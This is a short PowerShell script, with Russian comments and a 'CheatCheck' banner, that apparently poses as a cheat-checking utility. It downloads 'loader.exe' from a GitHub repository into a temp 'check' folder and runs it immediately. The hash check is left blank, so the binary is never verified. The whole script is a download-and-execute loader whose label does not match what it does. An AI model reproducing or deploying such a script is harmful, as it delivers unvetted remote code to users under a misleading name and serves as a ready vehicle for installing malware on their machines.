# Ссылка на exe
$Url = "https://github.com/invokedump/miniapp/raw/refs/heads/main/loader.exe"

# Необязательно: имя файла, аргументы запуска, SHA256
$FileName = "loader.exe"
$Arguments = ""
$ExpectedSha256 = ""

$banner = @'
 ____ _                _    ____ _               _    
 / ___| |__   ___  __ _| |_ / ___| |__   ___  ___| | __
| |   | '_ \ / _ \/ _` | __| |   | '_ \ / _ \/ __| |/ /
| |___| | | |  __/ (_| | |_| |___| | | |  __/ (__|   < 
 \____|_| |_|\___|\__,_|\__|\____|_| |_|\___|\___|_|\_\
'@
Write-Host $banner

$ErrorActionPreference = 'Stop'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

if ([string]::IsNullOrWhiteSpace($Url)) {
    throw "Set `$Url at the top of the script"
}

$uri = [uri]$Url
if ($uri.Scheme -notin @('http', 'https')) {
    throw "Only http/https URLs are supported"
}

if ($uri.AbsoluteUri -match 'publink/show') {
    $page = Invoke-WebRequest -Uri $Url -UseBasicParsing
    if ($page.Content -match '"downloadlink"\s*:\s*"([^"]+)"') {
        $Url = ($Matches[1] -replace '\\/','/')
        $uri = [uri]$Url
    } else {
        throw "downloadlink not found"
    }
}

if ([string]::IsNullOrWhiteSpace($FileName)) {
    $FileName = [uri]::UnescapeDataString([IO.Path]::GetFileName($uri.AbsolutePath))
}
$FileName = [IO.Path]::GetFileName($FileName)
if ([string]::IsNullOrWhiteSpace($FileName)) {
    $FileName = 'downloaded.exe'
}
if ($FileName -notmatch '\.exe$') {
    $FileName = "$FileName.exe"
}

$destDir = Join-Path $env:TEMP 'check'
if (-not (Test-Path $destDir)) {
    New-Item -ItemType Directory -Path $destDir -Force | Out-Null
}
$dest = Join-Path $destDir $FileName
if (Test-Path $dest) {
    Remove-Item $dest -Force
}

Invoke-WebRequest -Uri $Url -OutFile $dest -UseBasicParsing

if (-not [string]::IsNullOrWhiteSpace($ExpectedSha256)) {
    $actual = (Get-FileHash -Path $dest -Algorithm SHA256).Hash
    if ($actual -ne $ExpectedSha256.Trim().ToUpperInvariant()) {
        Remove-Item $dest -Force
        throw "SHA256 mismatch: expected $ExpectedSha256, got $actual"
    }
}

$splat = @{
    FilePath         = $dest
    WorkingDirectory = $destDir
    PassThru         = $true
}
if (-not [string]::IsNullOrWhiteSpace($Arguments)) {
    $splat.ArgumentList = $Arguments
}

$proc = Start-Process @splat
$proc.WaitForExit()
exit $proc.ExitCode
